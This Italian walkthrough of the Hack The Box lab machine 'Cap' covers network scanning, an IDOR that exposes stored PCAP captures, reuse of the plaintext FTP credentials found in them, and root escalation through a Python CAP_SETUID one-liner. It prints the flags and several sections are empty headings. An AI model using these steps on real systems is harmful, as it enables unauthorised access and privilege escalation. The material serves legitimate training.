<img align="left" src="https://htb-mp-prod-public-storage.s3.eu-central-1.amazonaws.com/avatars/70ea3357a2d090af11a0953ec8717e90.png" alt="Hack The Box - Cap" width="140">

<h3><img src="images/cap-title.svg" alt="Cap" width="88" height="44"></h3>
<p><strong>Facile · Linux</strong></p>
<br clear="all">

## 01. Ricognizione

### Scansione della rete e delle porte

Abbiamo iniziato la ricognizione di CAP con Nmap 7.991 per individuare le porte aperte e i servizi esposti all'indirizzo `10.129.244.28`.

```bash
nmap -sS -sU -T4 -A -v 10.129.244.28
```

Con `-sS` e `-sU` abbiamo esaminato le 1000 porte TCP e le 1000 porte UDP più comuni. Il parametro `-T4` accelera la scansione, `-A` abilita il riconoscimento del sistema operativo e dei servizi, gli script NSE predefiniti e il traceroute, mentre `-v` aumenta il dettaglio dei risultati.

#### Risultati della scansione

Estratto dei risultati originali:

```text
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-29 11:47 -0500

Nmap scan report for 10.129.244.28
Host is up (0.097s latency).
Not shown: 997 closed tcp ports (reset), 985 closed udp ports (port-unreach)
PORT      STATE         SERVICE         VERSION
21/tcp    open          ftp             vsftpd 3.0.3
22/tcp    open          ssh             OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
|_  256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
80/tcp    open          http            Gunicorn
| http-methods:
|_  Supported Methods: HEAD OPTIONS GET
|_http-server-header: gunicorn
|_http-title: Security Dashboard
68/udp    open|filtered dhcpc
1048/udp  open|filtered neod2
3664/udp  open|filtered ups-engine
19332/udp open|filtered unknown
20120/udp open|filtered unknown
20710/udp open|filtered unknown
21902/udp open|filtered unknown
32776/udp open|filtered sometimes-rpc16
34861/udp open|filtered unknown
37144/udp open|filtered unknown
42431/udp open|filtered unknown
49193/udp open|filtered unknown
49202/udp open|filtered unknown
62677/udp open|filtered unknown
62699/udp open|filtered unknown
Device type: general purpose|router
Running: Linux 5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Uptime guess: 45.890 days (since Wed Oct 14 15:43:41 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=264 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 53/tcp)
HOP RTT      ADDRESS
1   59.65 ms 10.10.14.1
2   60.10 ms 10.129.244.28

Nmap done: 1 IP address (1 host up) scanned in 1125.95 seconds
           Raw packets sent: 2550 (117.779KB) | Rcvd: 2103 (118.798KB)
```

#### Riepilogo della scansione

<p align="center">
  <img src="images/recon-scan-summary.svg" alt="Riepilogo della scansione Nmap" width="760">
</p>

#### Analisi tecnica

La parte TCP della scansione ha restituito tre porte aperte, mentre le altre 997 sono risultate chiuse.

| Porta | Stato | Servizio | Versione |
| --- | --- | --- | --- |
| 21/tcp | Aperta | FTP | vsftpd 3.0.3 |
| 22/tcp | Aperta | SSH | OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 |
| 80/tcp | Aperta | HTTP | Gunicorn |

Sulla porta 21 troviamo vsftpd, mentre sulla 22 è attivo OpenSSH. La porta 80 espone Gunicorn e una pagina intitolata **Security Dashboard**, sulla quale concentriamo il nostro approfondimento.

Delle 1000 porte UDP, 985 risultano chiuse e 15 sono classificate come `open|filtered`: l'assenza di risposta non permette di distinguere una porta aperta da una filtrata.

Nmap ipotizza Linux 5.x o MikroTik RouterOS 7.x, senza identificare con certezza la versione del sistema operativo.

#### Superficie di attacco

<p align="center">
  <img src="images/recon-attack-surface.svg" alt="Superficie di attacco di CAP con FTP, SSH e HTTP" width="760">
</p>

### Identificazione del server web Gunicorn

#### Funzionamento di Gunicorn

Gunicorn (Green Unicorn) è un server HTTP applicativo open source scritto in Python per ambienti UNIX/Linux. Gestisce le richieste HTTP e le inoltra alle applicazioni sviluppate, ad esempio, con Flask o Django. La sua presenza suggerisce quindi l'utilizzo di Python, ma non identifica il framework impiegato su CAP.

#### WSGI — Interfaccia tra server web e applicazione

Gunicorn utilizza tradizionalmente WSGI, l'interfaccia definita dalla [PEP 3333](https://peps.python.org/pep-3333/) che collega il server all'applicazione Python. Il server interpreta la richiesta HTTP e invoca l'applicazione, che restituisce lo stato, le intestazioni e il corpo della risposta.

<p align="center">
  <img src="images/recon-gunicorn-wsgi.svg" alt="Architettura WSGI tipica di Gunicorn" width="760">
</p>

*Il diagramma rappresenta un'architettura tipica. Non abbiamo ancora verificato la presenza di un proxy inverso né identificato il framework della macchina CAP.*

#### Architettura a processi pre-fork

Gunicorn adotta un modello a processi pre-fork: un processo principale supervisiona i processi di lavoro (worker), che accettano le connessioni sul socket condiviso ed elaborano le richieste HTTP.

<p align="center">
  <img src="images/recon-gunicorn-workers.svg" alt="Processo principale e processi di lavoro di Gunicorn con socket condiviso" width="760">
</p>

La scansione non permette di identificare il numero o il tipo di processi configurati su CAP.

#### Evidenze raccolte su CAP

```text
80/tcp    open          http            Gunicorn
| http-methods:
|_  Supported Methods: HEAD OPTIONS GET
|_http-server-header: gunicorn
|_http-title: Security Dashboard
```

Nmap identifica Gunicorn, senza indicarne la versione, e rileva i metodi HEAD, OPTIONS e GET sulla risorsa esaminata. Questi risultati non descrivono necessariamente tutti i metodi disponibili nell'applicazione.

#### Considerazioni sulla sicurezza

La versione di Gunicorn e la configurazione del servizio non sono ancora note, quindi non possiamo attribuire al server vulnerabilità specifiche. L'analisi della Security Dashboard ci permetterà di valutare il funzionamento dell'applicazione e i suoi controlli di accesso.

Riferimenti alla documentazione di Gunicorn ([Architettura](https://gunicorn.org/design/), [Installazione in produzione](https://gunicorn.org/deploy/), [Configurazione](https://gunicorn.org/reference/settings/)) e alla specifica Python [PEP 3333](https://peps.python.org/pep-3333/).

## 02. Enumerazione

### Identificazione delle tecnologie web con WhatWeb

Con la VPN HTB attiva, abbiamo analizzato la pagina principale del target:

```bash
whatweb --color=never http://10.129.244.28
```

Output ottenuto:

```text
http://10.129.244.28 [200 OK] Bootstrap, Country[RESERVED][ZZ], HTML5, HTTPServer[gunicorn], IP[10.129.244.28], JQuery[2.2.4], Modernizr[2.8.3.min], Script, Title[Security Dashboard], X-UA-Compatible[ie=edge]
```

La pagina risponde con HTTP 200 e presenta il titolo **Security Dashboard**. WhatWeb rileva Gunicorn e risorse frontend riconducibili a Bootstrap, jQuery 2.2.4 e Modernizr 2.8.3.min. Queste identificazioni non dimostrano da sole la presenza di vulnerabilità; il framework applicativo resta da verificare.

### Ricerca di percorsi con Gobuster

Abbiamo cercato percorsi usando la wordlist locale `common.txt` di DIRB e 25 thread:

```bash
gobuster dir -u http://10.129.244.28 -w /usr/share/wordlists/dirb/common.txt -t 25 -q --no-progress
```

La scansione è terminata con i seguenti risultati:

```text
data                 (Status: 302) [Size: 208] [--> http://10.129.244.28/]
ip                   (Status: 200) [Size: 17455]
netstat              (Status: 200) [Size: 30841]
```

| Percorso | Stato HTTP | Dimensione risposta | Osservazione |
| --- | --- | --- | --- |
| `/data` | 302 | 208 byte | Reindirizza alla pagina principale |
| `/ip` | 200 | 17455 byte | Risorsa accessibile da esaminare |
| `/netstat` | 200 | 30841 byte | Risorsa accessibile da esaminare |

La ricerca copre i nomi presenti nella wordlist utilizzata. Proseguiamo con l'esame della dashboard per comprendere le funzionalità esposte dall'applicazione.

### Analisi della Security Dashboard con Burp Suite

Abbiamo inviato tramite Burp Suite una richiesta alla pagina principale, senza credenziali né cookie di sessione:

```http
GET / HTTP/1.1
Host: 10.129.244.28
Connection: close

```

La risposta conferma che la dashboard è direttamente accessibile. Estratto delle intestazioni ricevute:

```http
HTTP/1.1 200 OK
Server: gunicorn
Content-Type: text/html; charset=utf-8
Content-Length: 19386
```

Nmap e WhatWeb avevano individuato il servizio web e il titolo **Security Dashboard**. L'esame dell'HTML restituito tramite Burp permette ora di riconoscere un'interfaccia dedicata al monitoraggio della sicurezza e alle funzionalità di diagnostica di rete.

#### Funzionalità esposte nel menu

| Voce del menu | Percorso | Funzione indicata dall'interfaccia |
| --- | --- | --- |
| Dashboard | `/` | Pagina riepilogativa degli indicatori di sicurezza |
| Security Snapshot (5 Second PCAP + Analysis) | `/capture` | Cattura del traffico per cinque secondi e relativa analisi |
| IP Config | `/ip` | Visualizzazione della configurazione IP |
| Network Status | `/netstat` | Visualizzazione dello stato della rete |

Il percorso **`/capture`** emerge dai collegamenti presenti nella pagina principale, aggiungendo una funzionalità a quelle già individuate con Gobuster. L'etichetta del menu descrive la produzione di una cattura **PCAP**, un formato che memorizza i pacchetti di rete e che può essere esaminato con strumenti come Wireshark o TShark. Il comportamento effettivo della funzione e l'accesso alle catture saranno verificati nel passaggio successivo.

La dashboard presenta inoltre tre riquadri: **Security Events**, **Failed Login Attempts** e **Port Scans (Unique IPs)**. Questi elementi descrivono lo scopo dell'interfaccia, ma la loro presenza non dimostra che i valori visualizzati derivino da un monitoraggio in tempo reale.

#### Nome visualizzato e controlli di accesso

Nell'area del profilo compare il nome **Nathan**, anche nella risposta alla richiesta priva di cookie. Lo annotiamo come possibile indizio per l'enumerazione degli utenti: il solo nome nell'interfaccia non conferma l'esistenza di un account di sistema né una sessione autenticata.

### Inventario di servizi e software con versioni

Abbiamo eseguito una scansione completa delle porte TCP con Nmap (`-p- -sV -sC`) e verificato il sistema via SSH con le credenziali recuperate dal PCAP.

#### Servizi esposti

| Porta | Servizio | Versione rilevata |
| --- | --- | --- |
| 21/tcp | FTP | vsftpd 3.0.3 |
| 22/tcp | SSH | OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 |
| 80/tcp | HTTP | Gunicorn 20.1.0 |

La scansione completa non ha rilevato altre porte TCP aperte.

#### Sistema operativo e kernel

| Componente | Versione |
| --- | --- |
| Sistema operativo | Ubuntu 20.04.2 LTS (Focal Fossa) |
| Kernel attivo | Linux 5.4.0-80-generic, x86_64 |
| Python | 3.8.5 |
| OpenSSL | 1.1.1f |

#### Applicazione web e dipendenze Python

Il servizio `analyzer.service` avvia Gunicorn dalla directory `/var/www/html` come utente `nathan`, in ascolto su `0.0.0.0:80`. I pacchetti Python installati includono:

| Componente | Versione |
| --- | --- |
| Gunicorn | 20.1.0 |
| Flask | 2.0.0 |
| Flask-Limiter | 1.4 |
| Werkzeug | 2.0.0 |
| Jinja2 | 3.0.0 |
| itsdangerous | 2.0.0 |
| dpkt | 1.9.5 |

#### Altri servizi di sistema attivi

Systemd riporta attivi anche `cron`, `rsyslog`, `snapd`, `open-vm-tools`, `systemd-networkd`, `systemd-resolved` e `systemd-timesyncd`. La verifica delle socket in ascolto conferma le porte 21, 22 e 80, oltre al resolver locale sulla porta 53 e DHCP sulla porta UDP 68.

## 03. Analisi delle vulnerabilità

### Sospetta vulnerabilità IDOR nell'accesso ai PCAP

Durante l'esame della funzionalità di cattura abbiamo modificato l'identificativo usato per selezionare un PCAP. Inserendo ID differenti è stato possibile scaricare catture relative a sessioni precedenti.

Questo comportamento ci porta a sospettare una vulnerabilità **IDOR (Insecure Direct Object Reference)**: modificando un riferimento controllabile dal client, riusciamo ad accedere a catture diverse da quella della sessione corrente. L'ipotesi è che l'applicazione restituisca il PCAP associato all'ID richiesto senza un adeguato controllo di autorizzazione sulla risorsa.

I PCAP possono contenere indirizzi, dettagli dei servizi e dati applicativi, incluse eventuali informazioni sensibili trasmesse tramite protocolli in chiaro. Il prossimo passaggio consiste nell'analizzare le catture scaricate con Wireshark o TShark.

Per completare la documentazione della prova, annoteremo il percorso esatto della richiesta, gli ID provati e le risposte ottenute.

### Analisi locale delle catture PCAP

Abbiamo analizzato con **TShark**, il componente da riga di comando di Wireshark, i sei file scaricati nella cartella locale `/home/kali/CTFs/CAP/Analy/`.

| File | Pacchetti | Risultato |
| --- | --- | --- |
| `0.pcap` | 72 | Traffico HTTP e FTP; scambio di autenticazione FTP con esito positivo |
| `1.pcap` | 0 | Cattura vuota |
| `2.pcap` | 0 | Cattura vuota |
| `3.pcap` | 0 | Cattura vuota |
| `4.pcap` | 7439 | Traffico TCP/HTTP; nessun header HTTP Authorization o richiesta POST rilevato |
| `5.pcap` | 6339 | Traffico TCP/HTTP; nessun header HTTP Authorization o richiesta POST rilevato |

#### Autenticazione FTP in chiaro in 0.pcap

Nel flusso TCP identificato da TShark con indice **3**, abbiamo rilevato:

| Pacchetto | Comando o codice FTP | Significato |
| --- | --- | --- |
| 36 | `USER` | Invio del nome utente |
| 40 | `PASS` | Invio della password |
| 42 | `230` | Il server conferma il login riuscito |

FTP trasmette i comandi di autenticazione in chiaro. In `0.pcap` abbiamo individuato le seguenti credenziali, leggibili anche nello screenshot di Wireshark:

| Campo | Valore |
| --- | --- |
| Username | `nathan` |
| Password | `Buck3tH4TF0RM3!` |

Il client invia `USER nathan`, poi il comando `PASS` con la password riportata sopra. Il server risponde **`230 Login successful.`**, confermando che l'autenticazione FTP è riuscita al momento della cattura.

<p align="center">
  <img src="images/wireshark-ftp-credentials-marked.png" alt="Wireshark: credenziali FTP in chiaro in 0.pcap e risposta 230 Login successful" width="1100">
</p>

*Versione annotata dello screenshot fornito durante la challenge: i marcatori evidenziano username e password nella colonna Info. È visibile anche la conferma del login FTP. [Screenshot originale](images/wireshark-ftp-credentials.png).*

La cattura documenta un accesso FTP riuscito; la validità attuale delle credenziali e il loro eventuale riutilizzo su altri servizi restano da verificare.

L'accessibilità di una cattura precedente rende concreto il rischio di esposizione di dati sensibili associato alla sospetta IDOR.

## 04. Sfruttamento delle vulnerabilità

## 05. Accesso iniziale

### Accesso FTP con le credenziali recuperate dal PCAP

Abbiamo provato le credenziali individuate in `0.pcap` sul servizio FTP esposto sulla porta 21:

```text
ftp 10.129.244.28
Name: nathan
Password: Buck3tH4TF0RM3!
230 Login successful.
```

L'autenticazione è riuscita e il server ci ha collocati nella directory `/home/nathan`. Il comando `LIST` ha mostrato il file `user.txt`, leggibile dall'utente autenticato.

### Acquisizione della flag utente

Abbiamo scaricato il file tramite FTP:

```text
RETR user.txt
58d8f9a18e4b800553a35224d8903a05
```

La flag utente è stata così recuperata. La catena osservata collega l'accesso ai PCAP tramite la sospetta IDOR al riutilizzo delle credenziali FTP in chiaro e all'accesso alla home di Nathan.

## 06. Acquisizione della flag utente

## 07. Elevazione dei privilegi

### Abuso della capability `CAP_SETUID` su Python

L'enumerazione locale con `getcap` ha rilevato:

```text
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

La capability `CAP_SETUID` consente al processo Python di cambiare il proprio UID. GTFOBins documenta l'uso di `os.setuid(0)` per avviare comandi con UID root quando Python possiede questa capability ([GTFOBins: Python — Capabilities](https://gtfobins.org/gtfobins/python/)).

Abbiamo verificato il percorso eseguendo:

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("id")'
```

L'output ha confermato `uid=0(root)`. L'applicazione della capability all'interprete Python ha quindi consentito l'escalation dei privilegi.

## 08. Acquisizione della flag di root

Con UID 0 abbiamo letto `/root/root.txt`:

```text
83b3635a97f94c7495fc5ad0eb6d263e
```

## 09. Catena di attacco

## 10. Mitigazione e contromisure

## 11. Considerazioni finali

## 12. Strumenti e riferimenti
